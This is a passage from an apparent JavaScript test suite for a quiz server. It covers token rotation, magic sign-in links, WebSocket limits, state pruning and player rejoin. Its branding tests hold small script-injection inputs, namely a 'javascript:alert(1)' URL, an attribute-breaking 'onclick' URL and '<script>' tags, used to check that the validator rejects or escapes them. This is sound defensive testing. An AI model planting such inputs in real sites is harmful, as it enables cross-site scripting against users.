    ok(r5.status === 302 && /error=1/.test(r5.headers.location || ''), 'consumed token stays dead after re-import');
    clearLoginFailures('127.0.0.1');
  }

  section('Keys: end-to-end — remint + links from a separate process against a live server');
  {
    const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'omegaquiz-keys-'));
    const port = await freePort();
    const env = { ...process.env, AUTO_PROVISION_SECRETS: 'true', DATA_DIR: dataDir, PORT: String(port), NODE_ENV: 'test', PUBLIC_BASE_URL: 'https://e2e.example.com' };
    delete env.HOST_TOKEN; delete env.ADMIN_TOKEN; delete env.COOKIE_SECRET;
    const child = spawn(process.execPath, [path.join(__dirname, '..', 'server.js')], { env, stdio: ['ignore', 'pipe', 'pipe'] });
    let childOut = '';
    child.stdout.on('data', d => { childOut += d; });
    child.stderr.on('data', d => { childOut += d; });
    let exited = null;
    child.on('exit', (code, sig) => { exited = { code, sig }; });
    let up = false;
    for (let i = 0; i < 100 && !exited && !up; i++) {
      try { const r = await rawRequest(port, 'GET', '/health'); if (r.status === 200) up = true; } catch {}
      if (!up) await new Promise(r => setTimeout(r, 100));
    }
    ok(up, 'child server with AUTO_PROVISION_SECRETS=true came up' + (up ? '' : ' — output: ' + childOut.slice(-600)));
    const secretsPath = path.join(dataDir, 'secrets.json');
    let s0 = {};
    try { s0 = JSON.parse(fs.readFileSync(secretsPath, 'utf8')); } catch {}
    ok(typeof s0.hostToken === 'string' && typeof s0.adminToken === 'string' && typeof s0.cookieSecret === 'string', 'secrets.json auto-provisioned with all three values');
    if (process.platform !== 'win32') ok((fs.statSync(secretsPath).mode & 0o777) === 0o600, 'secrets.json is mode 0600');

    const form = (role, token) => `role=${role}&token=${encodeURIComponent(token)}&next=${encodeURIComponent('/' + role)}`;
    const hdr = { 'Content-Type': 'application/x-www-form-urlencoded' };
    const l0 = await rawRequest(port, 'POST', '/auth/login', { headers: hdr, body: form('host', s0.hostToken) });
    ok(l0.status === 302 && l0.headers.location === '/host', 'original host token signs in');

    // --- remint host from a separate process ---
    const re = await runCli(['remint', 'host'], env);
    ok(re.code === 0, 'remint host exits 0' + (re.code === 0 ? '' : ' — ' + re.stdout + re.stderr));
    const m = re.stdout.match(/HOST_TOKEN = (\S+)/);
    const newHost = m ? m[1] : '';
    ok(newHost.startsWith('host-') && newHost !== s0.hostToken, 'remint printed a new HOST_TOKEN');
    ok(!re.stdout.includes(s0.adminToken) && !/^\s*\{"ts"/m.test(re.stdout), 'remint output is human text and never shows the admin token');
    const s1 = JSON.parse(fs.readFileSync(secretsPath, 'utf8'));
    ok(s1.hostToken === newHost && s1.adminToken === s0.adminToken && s1.cookieSecret === s0.cookieSecret, 'secrets.json: host rotated, admin + cookie untouched');
    ok(s1.rotatedAt && typeof s1.rotatedAt.host === 'string', 'rotatedAt.host recorded');
    if (process.platform !== 'win32') ok((fs.statSync(secretsPath).mode & 0o777) === 0o600, 'secrets.json still 0600 after rotation');
    ok(!fs.readdirSync(dataDir).some(f => f.endsWith('.tmp')), 'no temp file left behind');

    const lOld = await rawRequest(port, 'POST', '/auth/login', { headers: hdr, body: form('host', s0.hostToken) });
    ok(lOld.status === 302 && /error=1/.test(lOld.headers.location || ''), 'old host token rejected by the RUNNING server (no restart)');
    const lNew = await rawRequest(port, 'POST', '/auth/login', { headers: hdr, body: form('host', newHost) });
    ok(lNew.status === 302 && lNew.headers.location === '/host', 'new host token accepted by the running server');
    const lAdmin = await rawRequest(port, 'POST', '/auth/login', { headers: hdr, body: form('admin', s0.adminToken) });
    ok(lAdmin.status === 302 && lAdmin.headers.location === '/admin', 'admin token unaffected');

    // --- links from a separate process ---
    const li = await runCli(['links', 'admin'], env);
    ok(li.code === 0, 'links admin exits 0' + (li.code === 0 ? '' : ' — ' + li.stdout + li.stderr));
    const um = li.stdout.match(/https:\/\/e2e\.example\.com\/auth\/magic\?t=([A-Za-z0-9_-]+)/);
    ok(!!um, 'links printed a magic URL on the configured public base');
    ok(fs.existsSync(path.join(dataDir, 'signin-links.json')), 'signin-links.json written');
    const li2 = await runCli(['links', 'host'], env);
    const um2 = li2.stdout.match(/\/auth\/magic\?t=([A-Za-z0-9_-]+)/);
    ok(li2.code === 0 && !!um2, 'a second links invocation works (appends, does not clobber)');
    const magicForm = t => ({ headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 't=' + encodeURIComponent(t) });
    const g1 = await rawRequest(port, 'POST', '/auth/magic', magicForm(um ? um[1] : 'x'));
    ok(g1.status === 302 && g1.headers.location === '/admin' && (g1.setCookie || []).some(c => c.startsWith('omegaquiz_sess=')), 'file-minted admin link signs in on the running server');
    const li3 = await runCli(['links', 'host', '--hours', '48', '--reusable'], env);
    const um3 = li3.stdout.match(/\/auth\/magic\?t=([A-Za-z0-9_-]+)/);
    ok(li3.code === 0 && !!um3 && /reusable until they expire, valid 2880 min/.test(li3.stdout), 'links --hours 48 --reusable mints a reusable two-day link');
    const g2 = await rawRequest(port, 'POST', '/auth/magic', magicForm(um2 ? um2[1] : 'x'));
    ok(g2.status === 302 && g2.headers.location === '/host', 'file-minted host link (second invocation) also signs in');
    const g3a = await rawRequest(port, 'POST', '/auth/magic', magicForm(um3 ? um3[1] : 'x'));
    const g3b = await rawRequest(port, 'POST', '/auth/magic', magicForm(um3 ? um3[1] : 'x'));
    ok(g3a.status === 302 && g3a.headers.location === '/host' && g3b.status === 302 && g3b.headers.location === '/host', 'the reusable file-minted link signs in twice');
    ok(!fs.existsSync(path.join(dataDir, 'signin-links.json')), 'signin-links.json consumed');

    // --- refusals ---
    const rf = await runCli(['remint', 'admin'], { ...env, ADMIN_TOKEN: 'forced-by-env-' + 'x'.repeat(20) });
    ok(rf.code === 1 && /environment/i.test(rf.stdout) && /fly secrets set ADMIN_TOKEN=admin-/.test(rf.stdout), 'remint refuses an env-managed token and prints the fly command');
    const s2 = JSON.parse(fs.readFileSync(secretsPath, 'utf8'));
    ok(s2.adminToken === s0.adminToken, 'refused rotation did not touch the file');
    const rb = await runCli(['remint', 'bogus'], env);
    ok(rb.code === 2, 'remint with an unknown role exits 2');
    const rh = await runCli(['--help'], env);
    ok(rh.code === 0 && /remint <admin\|host\|all>/.test(rh.stdout) && /links \[admin\|host\|all\]/.test(rh.stdout), '--help documents the subcommands');

    // --- a subcommand on a fresh volume must not provision a secrets file ---
    const freshDir = fs.mkdtempSync(path.join(os.tmpdir(), 'omegaquiz-fresh-'));
    const lf = await runCli(['links'], { ...env, DATA_DIR: freshDir });
    ok(lf.code === 0 && !fs.existsSync(path.join(freshDir, 'secrets.json')), 'links on a fresh DATA_DIR does not create secrets.json');

    child.kill('SIGTERM');
    await new Promise(r => { if (exited) return r(); child.on('exit', r); setTimeout(r, 4000); });
    ok(exited && exited.code === 0, 'child server shut down cleanly');
  }
}

// ----------------------------------------------------------------------------
// WS robustness: protocol errors must not escape as uncaughtException
// ----------------------------------------------------------------------------
async function wsRobustnessTests() {
  section('WS: oversized frame from an unauthenticated socket is dropped, not fatal');
  {
    const ws = await openWs();
    ws.on('error', () => {});
    const closed = new Promise(r => ws.on('close', code => r(code)));
    ws.send(Buffer.alloc(5 * 1024 * 1024, 0x41));
    const code = await Promise.race([closed, new Promise(r => setTimeout(() => r('timeout'), 4000))]);
    ok(code === 1009, `socket closed with 1009 (got ${code})`);
    const h = await request('GET', '/health');
    ok(h.status === 200, 'server still healthy after the oversized frame');
  }
  section('WS: non-admin messages above 16 KiB are dropped before parsing');
  {
    const ws = await openWs();
    ws.on('error', () => {});
    const closed = new Promise(r => ws.on('close', code => r(code)));
    ws.send(JSON.stringify({ type: 'player:join', pad: 'x'.repeat(20000) }));
    const code = await Promise.race([closed, new Promise(r => setTimeout(() => r('timeout'), 2000))]);
    ok(code === 1009, `20 KB unauthenticated message → close 1009 (got ${code})`);
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const aws = await openWs({ cookie: admin.cookie });
    aws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(aws, m => m.type === 'admin:init');
    aws.send(JSON.stringify({ type: 'noop', pad: 'x'.repeat(20000) }));
    await new Promise(r => setTimeout(r, 300));
    ok(aws.readyState === 1, 'an admin socket may send larger messages');
    try { aws.close(); } catch {}
  }
}

// ----------------------------------------------------------------------------
// Expired-state sweep (v1.1.2): failure buckets, sessions and magic links are
// dropped once expired instead of living until the next success / use.
// pruneExpiredState(now) takes the clock as a parameter, so we fast-forward it
// — which also expires every session and magic link the earlier tests minted,
// hence this runs after them and before dataWipeTests (which signs in afresh).
// ----------------------------------------------------------------------------
async function stateSweepTests() {
  section('Expired-state sweep (v1.1.2): failure buckets, sessions and magic links are bounded');
  const loginIp = '198.51.100.77', joinIp = '198.51.100.78';
  clearLoginFailures(loginIp); clearJoinFailures(joinIp);
  const before = inMemoryStateSizes();
  for (let i = 0; i < LOGIN_FAILURE_MAX; i++) recordLoginFailure(loginIp);
  for (let i = 0; i < JOIN_FAILURE_MAX; i++) recordJoinFailure(joinIp);
  const sid = createSession('host', loginIp);
  const magic = mintMagicToken('host');
  const t0 = Date.now();
  const grew = (sizes) => sizes.loginFailures === before.loginFailures + 1 && sizes.joinFailures === before.joinFailures + 1
    && sizes.sessions === before.sessions + 1 && sizes.magicLinks === before.magicLinks + 1;
  ok(grew(inMemoryStateSizes()), 'setup: one new entry in each map');
  ok(isBlocked(loginIp) && isJoinBlocked(joinIp) && !!getSession(sid), 'setup: both IPs blocked, session live');

  pruneExpiredState(t0);
  ok(grew(inMemoryStateSizes()), 'sweep at "now" keeps every live entry');

  // Join: 60 s window, 5 min block. Login: 15 min window, 5 min block.
  pruneExpiredState(t0 + JOIN_WINDOW_MS + 1000);
  ok(inMemoryStateSizes().joinFailures === before.joinFailures + 1, 'join bucket survives while its block is still active (window elapsed)');
  pruneExpiredState(t0 + JOIN_BLOCK_MS + 1000);
  ok(inMemoryStateSizes().joinFailures === before.joinFailures, 'join bucket dropped once window AND block have expired');
  ok(inMemoryStateSizes().loginFailures === before.loginFailures + 1, 'login bucket survives while its 15-minute window is still open (block expired)');
  pruneExpiredState(t0 + LOGIN_WINDOW_MS + 1000);
  ok(inMemoryStateSizes().loginFailures === before.loginFailures, 'login bucket dropped once window AND block have expired');
  ok(!isBlocked(loginIp) && !isJoinBlocked(joinIp), 'swept IPs read as unblocked');
  ok(!!getSession(sid) && inMemoryStateSizes().sessions === before.sessions + 1, 'session (4 h TTL) untouched by the 15-minute sweep');

  pruneExpiredState(t0 + Math.max(SESSION_TTL_MS, MAGIC_TTL_MS) + 1000);
  ok(getSession(sid) === null, 'expired session swept: getSession returns null');
  ok(consumeMagicToken(magic) === null, 'expired magic link swept: consume returns null');
  ok(inMemoryStateSizes().sessions === 0 && inMemoryStateSizes().magicLinks === 0, 'every session and magic link older than the fast-forwarded clock is gone');

  // A bucket still counting strikes is never dropped early: the sweep
  // predicate is exactly the reset branch of record*Failure.
  clearLoginFailures(loginIp);
  recordLoginFailure(loginIp);
  pruneExpiredState(Date.now() + LOGIN_WINDOW_MS - 5000);
  ok(isBlocked(loginIp) === false && inMemoryStateSizes().loginFailures >= 1, 'a bucket with strikes inside its window survives the sweep');
  clearLoginFailures(loginIp);
  ok(typeof pruneExpiredState() === 'undefined', 'pruneExpiredState() with no argument uses the real clock (timer call shape)');
}

// ----------------------------------------------------------------------------
// Host screen: host:state reaches every socket that announced host:hello,
// whichever of the two roles it holds
// ----------------------------------------------------------------------------
async function hostScreenTests() {
  section('Host screen: an admin session on /host receives host:state (join code)');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'host:hello' }));
    let st = null;
    try { st = await waitMessage(ws, m => m.type === 'host:state', 2000); } catch {}
    ok(st && st.state && /^\d{6}$/.test(String(st.state.joinCode)), 'admin socket gets host:state with a 6-digit join code after host:hello');
    ok(st && st.state.phase === 'lobby' && typeof st.state.playerCount === 'number', 'host:state carries phase and player count');
    // A later push (another screen saying hello) must reach it too.
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const ws2 = await openWs({ cookie: host.cookie });
    const later = waitMessage(ws, m => m.type === 'host:state', 2000);
    ws2.send(JSON.stringify({ type: 'host:hello' }));
    let again = null;
    try { again = await later; } catch {}
    ok(again && again.state.joinCode === st.state.joinCode, 'subsequent host-state pushes reach the admin socket on the host screen');
    const hostSt = await waitMessage(ws2, m => m.type === 'host:state', 2000);
    ok(st && hostSt.state.joinCode === st.state.joinCode, 'host-role socket still receives host:state');
    try { ws.close(); ws2.close(); } catch {}
  }

  section('Host screen: the admin dashboard socket is not subscribed to host:state');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const dash = await openWs({ cookie: admin.cookie });
    dash.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(dash, m => m.type === 'admin:init');
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const board = await openWs({ cookie: host.cookie });
    const leak = waitMessage(dash, m => m.type === 'host:state', 600);
    board.send(JSON.stringify({ type: 'host:hello' }));
    await waitMessage(board, m => m.type === 'host:state', 2000);
    let leaked = false;
    try { await leak; leaked = true; } catch {}
    ok(!leaked, 'dashboard socket (admin:hello only) did not receive host:state');
    try { dash.close(); board.close(); } catch {}
  }

  section('Host screen: unauthenticated host:hello is refused and closed');
  {
    const ws = await openWs();
    ws.on('error', () => {});
    const closed = new Promise(r => ws.on('close', () => r(true)));
    ws.send(JSON.stringify({ type: 'host:hello' }));
    const err = await waitMessage(ws, m => m.type === 'error', 2000);
    ok(/not signed in as host/i.test(err.error), 'error names the missing sign-in');
    const c = await Promise.race([closed, new Promise(r => setTimeout(() => r(false), 2000))]);
    ok(c === true, 'socket is closed by the server');
  }

  section('Host screen: served markup carries the waiting-for-state notice');
  {
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const page = await request('GET', '/host', { headers: { cookie: host.cookie } });
    ok(page.status === 200 && page.body.includes('id="stateWait"') && page.body.includes('role="status"'), 'host page has the hidden state-wait status line');
  }
}

// ----------------------------------------------------------------------------
// Branding: end-of-game CTA + presentation style
// ----------------------------------------------------------------------------
async function presentationTests() {
  section('Branding: presentationStyle and end-of-game CTA validation');
  {
    ok(validateBranding({ presentationStyle: 'dramatic' }).presentationStyle === 'dramatic', 'strict: dramatic accepted');
    ok(validateBranding({ presentationStyle: 'standard' }).presentationStyle === 'standard', 'strict: standard accepted');
    let threw = false; try { validateBranding({ presentationStyle: 'loud' }); } catch { threw = true; }
    ok(threw, 'strict: unknown presentationStyle rejected');
    ok(validateBranding({ presentationStyle: 'loud' }, { tolerant: true }).presentationStyle === 'standard', 'tolerant: unknown presentationStyle falls back to standard');
    ok(validateBranding({}).presentationStyle === 'standard', 'default is standard');
    const cta = validateBranding({ endGameCtaLabel: 'Book time with IT', endGameCtaUrl: 'https://cal.example.com/it' });
    ok(cta.endGameCtaLabel === 'Book time with IT' && cta.endGameCtaUrl === 'https://cal.example.com/it', 'end-of-game CTA label + https URL accepted');
    ok(validateBranding({ endGameCtaUrl: 'mailto:it@example.com' }).endGameCtaUrl === 'mailto:it@example.com', 'mailto: accepted');
    threw = false; try { validateBranding({ endGameCtaUrl: 'javascript:alert(1)' }); } catch { threw = true; }
    ok(threw, 'javascript: URL rejected');
    threw = false; try { validateBranding({ endGameCtaUrl: 'https://x.example/"onclick' }); } catch { threw = true; }
    ok(threw, 'URL with a quote rejected');
    ok(validateBranding({ endGameCtaLabel: 'x'.repeat(100) }).endGameCtaLabel.length === 60, 'label capped at 60 chars');
    ok(validateBranding({ endGameCtaLabel: '<b>Book</b>' }).endGameCtaLabel === '&lt;b&gt;Book&lt;/b&gt;', 'label goes through the HTML allowlist');
    // The closed-session pair still validates the same way (shared code path).
    threw = false; try { validateBranding({ closedSessionCtaUrl: 'ftp://x' }); } catch { threw = true; }
    ok(threw, 'closedSessionCtaUrl still rejects non-http schemes');
    // Env defaults.
    const saved = { p: process.env.PRESENTATION_STYLE, l: process.env.END_GAME_CTA_LABEL, u: process.env.END_GAME_CTA_URL };
    process.env.PRESENTATION_STYLE = 'dramatic'; process.env.END_GAME_CTA_LABEL = 'Talk to IT'; process.env.END_GAME_CTA_URL = 'https://it.example.com/book';
    const fromEnv = brandingFromEnv();
    ok(fromEnv.presentationStyle === 'dramatic' && fromEnv.endGameCtaLabel === 'Talk to IT' && fromEnv.endGameCtaUrl === 'https://it.example.com/book', 'brandingFromEnv reads PRESENTATION_STYLE + END_GAME_CTA_*');
    process.env.PRESENTATION_STYLE = 'bogus';
    ok(brandingFromEnv().presentationStyle === 'standard', 'brandingFromEnv ignores an unknown PRESENTATION_STYLE');
    for (const [k, v] of [['PRESENTATION_STYLE', saved.p], ['END_GAME_CTA_LABEL', saved.l], ['END_GAME_CTA_URL', saved.u]]) { if (v === undefined) delete process.env[k]; else process.env[k] = v; }
  }

  section('Branding: presentation + CTA round-trip through the admin and /branding.json');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    const before = JSON.parse((await request('GET', '/branding.json')).body);
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { presentationStyle: 'dramatic', endGameCtaLabel: 'Book time with IT', endGameCtaUrl: 'https://cal.example.com/it' } } }));
    const saved = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error', 3000);
    ok(saved.type === 'branding:saved', 'branding:update accepted');
    const b = JSON.parse((await request('GET', '/branding.json')).body);
    ok(b.presentationStyle === 'dramatic' && b.endGameCtaLabel === 'Book time with IT' && b.endGameCtaUrl === 'https://cal.example.com/it', '/branding.json exposes the new fields to the player page');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { presentationStyle: 'loud' } } }));
    const rej = await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error', 3000);
    ok(rej.type === 'error' && /presentationStyle/.test(rej.error), 'admin form rejects an unknown presentation style');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { presentationStyle: before.presentationStyle || 'standard', endGameCtaLabel: before.endGameCtaLabel || '', endGameCtaUrl: before.endGameCtaUrl || '' } } }));
    await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error', 3000);
    try { ws.close(); } catch {}
  }

  section('Branding: served markup carries the end-of-game actions and dramatic-mode hooks');
  {
    const player = await request('GET', '/');
    ok(player.body.includes('id="endEmailResultsBtn"') && player.body.includes('id="endCtaLink"'), 'player end screen has the email button and CTA link');
    ok(player.body.includes('id="audioToggle"') && player.body.includes("case 'drumroll'") && player.body.includes('html.dramatic .answer-btn.enter'), 'player page has the speaker toggle, drum-roll and entry animation');
    ok(player.body.includes('rel="noopener noreferrer" target="_blank"'), 'CTA opens in a new tab safely');
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const board = await request('GET', '/host', { headers: { cookie: host.cookie } });
    ok(board.body.includes("case 'suspense'") && board.body.includes('id="endCtaLine"') && board.body.includes('.answers.drumroll .answer'), 'host board has the suspense sting, CTA line and drum-roll pulse');
    ok(board.body.includes('id="stageTitle"') && !board.body.includes('Phishing Edition'), 'host game-stage header is branded, not hard-coded');
    ok(player.body.includes("brandingCategory === 'cyber'") && player.body.includes('Strong run — you got most of them right.'), 'player end-screen copy is category-aware');
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const dash = await request('GET', '/admin', { headers: { cookie: admin.cookie } });
    ok(dash.body.includes('name="brandingPresentation"') && dash.body.includes('id="brandingEndCtaLabel"') && dash.body.includes('id="brandingEndCtaUrl"'), 'Branding tab has the Presentation radios and CTA inputs');
  }
}

// ----------------------------------------------------------------------------
// Branding: the quiz title is editable, may be blank with a company name, and
// brands the sign-in page
// ----------------------------------------------------------------------------
async function quizTitleTests() {
  section('Branding: quiz title is editable, blank-with-company allowed, sign-in page branded');
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const ws = await openWs({ cookie: admin.cookie });
  ws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(ws, m => m.type === 'admin:init');
  const before = JSON.parse((await request('GET', '/branding.json')).body);
  async function setBranding(patch) {
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: patch } }));
    const m = await waitMessage(ws, x => x.type === 'branding:saved' || x.type === 'error', 3000);
    ok(m.type === 'branding:saved', 'branding:update accepted for ' + JSON.stringify(patch).slice(0, 60));
    return JSON.parse((await request('GET', '/branding.json')).body);
  }

  const b1 = await setBranding({ companyName: 'ACME Corp', quizTitle: 'Security Challenge' });
  ok(b1.quizTitle === 'Security Challenge' && b1.companyName === 'ACME Corp', 'custom quiz title persisted alongside the company name');
  const login1 = await request('GET', '/auth/login?role=admin');
  ok(login1.status === 200 && login1.body.includes('<title>Sign in — ACME Corp — Security Challenge</title>'), 'sign-in <title> shows company and quiz title');
  ok(login1.body.includes('<h1>ACME Corp — Security Challenge</h1>'), 'sign-in heading shows company and quiz title');
  ok(!/<h1>Omega Quiz<\/h1>/.test(login1.body), 'sign-in page no longer hard-codes the product name');

  const b2 = await setBranding({ companyName: 'ACME Corp', quizTitle: '' });
  ok(b2.quizTitle === '', 'blank quiz title is kept when a company name is set');
  const login2 = await request('GET', '/auth/login?role=host');
  ok(login2.body.includes('<h1>ACME Corp</h1>') && login2.body.includes('<title>Sign in — ACME Corp</title>'), 'sign-in page shows the company alone when the title is blank');

  const b3 = await setBranding({ companyName: '', quizTitle: '' });
  ok(b3.quizTitle === 'Omega Quiz', 'blank quiz title with no company name falls back to the default');
  const login3 = await request('GET', '/auth/login?role=admin');
  ok(login3.body.includes('<h1>Omega Quiz</h1>'), 'sign-in page falls back to the default title');

  const b4 = await setBranding({ companyName: '', quizTitle: '<em>Cyber</em> Night <script>x</script>' });
  ok(b4.quizTitle === '<em>Cyber</em> Night &lt;script&gt;x&lt;/script&gt;', 'quiz title goes through the HTML allowlist (got: ' + b4.quizTitle + ')');
  const login4 = await request('GET', '/auth/login?role=admin');
  ok(login4.body.includes('<title>Sign in — Cyber Night &lt;script&gt;x&lt;/script&gt;</title>'), 'sign-in <title> strips allowlisted tags and keeps escaped text');
  ok(login4.body.includes('<h1><em>Cyber</em> Night &lt;script&gt;x&lt;/script&gt;</h1>'), 'sign-in heading keeps the allowlisted markup');

  const b5 = await setBranding({ companyName: '', quizTitle: 'x'.repeat(120) });
  ok(b5.quizTitle.length === 80, 'quiz title capped at 80 chars');

  // Served markup: the field exists, and the host board no longer ships the old placeholder heading.
  const adminPage = await request('GET', '/admin', { headers: { cookie: admin.cookie } });
  ok(adminPage.status === 200 && adminPage.body.includes('id="brandingQuizTitleInput"'), 'Branding tab has the quiz-title input');
  ok(adminPage.body.includes('brandingQuizTitleInput\').value,') || adminPage.body.includes("brandingQuizTitleInput').value,"), 'save handler reads the quiz-title input');
  const hostPage = await request('GET', '/host', { headers: { cookie: admin.cookie } });
  ok(hostPage.status === 200 && !hostPage.body.includes('OmegaQuiz Employee'), 'host board placeholder heading is gone');
  const playerPage = await request('GET', '/');
  ok(playerPage.status === 200 && !playerPage.body.includes("'My Omega Quiz results'"), 'results email no longer hard-codes the product name');

  // Leave branding the way we found it for the tests that follow.
  await setBranding({ companyName: before.companyName, quizTitle: before.quizTitle, tagline: before.tagline });
  try { ws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// Event hardening (30 Sep 2026 session): rejoin with a saved seat, lobby
// reclaim, heartbeat, join limiter, persisted join code, reset notice,
// per-player pushes, crash guards, and the page-side fixes
// ----------------------------------------------------------------------------
async function eventHardeningTests() {
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const aws = await openWs({ cookie: admin.cookie });
  let adminState = null;
  aws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminState = m.state; } catch {} });
  aws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(aws, m => m.type === 'admin:init');
  const host = (action, payload) => aws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
  async function until(pred, timeout = 3000) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeout) { if (adminState && pred(adminState)) return adminState; await new Promise(r => setTimeout(r, 20)); }
    throw new Error('until() timed out; phase=' + (adminState && adminState.phase));
  }
  async function freshLobby() {
    const before = adminState && adminState.joinCode;
    host('reset-game');
    return until(s => s.phase === 'lobby' && s.joinCode !== before && s.playerCount === 0);
  }
  async function join(ws, fields) {
    ws.send(JSON.stringify({ type: 'player:join', ...fields }));
    return waitMessage(ws, m => m.type === 'player:joined' || m.type === 'error', 2000).catch(() => ({ type: 'timeout' }));
  }
  function collect(ws) { const list = []; ws.on('message', raw => { try { list.push(JSON.parse(raw)); } catch {} }); return list; }
  const sockets = [];
  async function phone() { const w = await openWs(); sockets.push(w); return w; }
  const pause = ms => new Promise(r => setTimeout(r, ms));

  aws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
  await waitMessage(aws, m => m.type === 'admin:questions', 3000);
  clearJoinFailures('127.0.0.1');

  section('Event hardening: a phone rejoins with its saved seat while the server still holds its old connection');
  const lobby = await freshLobby();
  const a1 = await phone();
  const j1 = await join(a1, { name: 'Quiet Drop', email: 'quiet@test.example', joinCode: lobby.joinCode });
  ok(j1.type === 'player:joined', 'player joins');
  const a1Closed = new Promise(r => a1.on('close', code => r(code)));
  const a1Replaced = waitMessage(a1, m => m.type === 'player:replaced', 2000).then(() => true, () => false);
  const a2 = await phone();
  const j2 = await join(a2, { name: 'Quiet Drop', email: 'quiet@test.example', joinCode: lobby.joinCode, reconnectId: j1.playerId });
  ok(j2.type === 'player:joined' && j2.playerId === j1.playerId, 'rejoin in the lobby is accepted while the old connection is open (was: "already registered")');
  ok(await a1Replaced, 'the old connection is told it was replaced');
  ok((await Promise.race([a1Closed, pause(2000).then(() => null)])) === 4001, 'the old connection is closed with code 4001');
  await pause(150); // let a late close from the old connection land before checking
  const swapped = await until(s => s.playerCount === 1 && s.players[0].online === true).catch(() => null);
  ok(swapped && swapped.players[0].id === j1.playerId, 'one seat, still online after the old connection closed');

  section('Event hardening: mid-game rejoin with the old connection open, and long after the reconnect window');
  const b1 = await phone();
  const jb = await join(b1, { name: 'Late Return', email: 'late@test.example', joinCode: lobby.joinCode });
  host('start-game');
  await until(s => s.phase === 'question');
  const a3 = await phone();
  const j3 = await join(a3, { name: 'Quiet Drop', email: 'quiet@test.example', joinCode: lobby.joinCode, reconnectId: j1.playerId });
  ok(j3.type === 'player:joined' && j3.playerId === j1.playerId, 'mid-game rejoin with the old connection still open is accepted (was: "joining is closed")');
  await pause(150);
  const stillOnline = adminState.players.find(p => p.id === j1.playerId);
  ok(stillOnline && stillOnline.online === true, 'the replaced connection closing late does not mark the player offline');
  b1.close();
  await until(s => { const p = s.players.find(x => x.id === jb.playerId); return p && !p.online && p.disconnectedAt; });
  srv.game.players.get(jb.playerId).disconnectedAt = Date.now() - 10 * 60 * 1000;
  const b2 = await phone();
  const jb2 = await join(b2, { name: 'Late Return', email: 'late@test.example', joinCode: lobby.joinCode, reconnectId: jb.playerId });
  ok(jb2.type === 'player:joined' && jb2.playerId === jb.playerId, 'rejoin 10 minutes after dropping is accepted (was: refused once the 5-minute window lapsed)');
  const x1 = await phone();
  const jx = await join(x1, { name: 'Late Return', email: 'someone-else@test.example', joinCode: lobby.joinCode, reconnectId: jb.playerId });
  ok(jx.type === 'error' && jx.code === 'game-started', 'a seat ID presented with a different email does not get the seat');
  const b2Msgs = collect(b2);
  const a3Msgs = collect(a3);
  host('close-question');
  await until(s => s.phase === 'reveal');
  await pause(150);
  ok(b2Msgs.some(m => m.type === 'player:state' && m.state.phase === 'reveal'), 'the late rejoiner receives state updates');
  ok(a3Msgs.some(m => m.type === 'player:state' && m.state.phase === 'reveal'), 'the phone that replaced a live connection receives state updates');

  section('Event hardening: an answer updates the answering phone, the board and admin, not every phone');
  const lobby2 = await freshLobby();
  const pA = await phone();
  await join(pA, { name: 'Answer A', email: 'answer-a@test.example', joinCode: lobby2.joinCode });
  const pB = await phone();
  await join(pB, { name: 'Answer B', email: 'answer-b@test.example', joinCode: lobby2.joinCode });
  const hostLogin = await loginAs('host', process.env.HOST_TOKEN);
  const hws = await openWs({ cookie: hostLogin.cookie });
  sockets.push(hws);
  hws.send(JSON.stringify({ type: 'host:hello' }));
  await waitMessage(hws, m => m.type === 'host:state');
  host('start-game');
  await until(s => s.phase === 'question');
  await pause(150);
  const aMsgs = collect(pA), bMsgs = collect(pB), hMsgs = collect(hws);
  pA.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
  await until(s => s.answeredCount === 1);
  await pause(200);
  ok(aMsgs.some(m => m.type === 'player:state' && m.state.you.myAnswer === 1), 'the answering phone gets its own state');
  ok(!bMsgs.some(m => m.type === 'player:state'), 'the other phone gets nothing (was: every phone re-sent its whole state)');
  ok(hMsgs.some(m => m.type === 'host:state' && m.state.answeredCount === 1), 'the board gets the new answered count');

  section('Event hardening: Reset game tells connected phones and detaches them');
  const resetSeen = waitMessage(pB, m => m.type === 'game:reset', 2000).then(() => true, () => false);
  const lobby3 = await freshLobby();
  ok(await resetSeen, 'a connected phone is told the game was reset');
  pB.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
  await pause(100);
  ok(srv.game.players.size === 0, 'the detached phone is not part of the new game');
  const jB2 = await join(pB, { name: 'Answer B', email: 'answer-b@test.example', joinCode: lobby3.joinCode });
  ok(jB2.type === 'player:joined', 'the phone can join the new game on the same connection');

  section('Event hardening: in the lobby, the same email from a new device takes over an offline seat');
  const r1 = await phone();
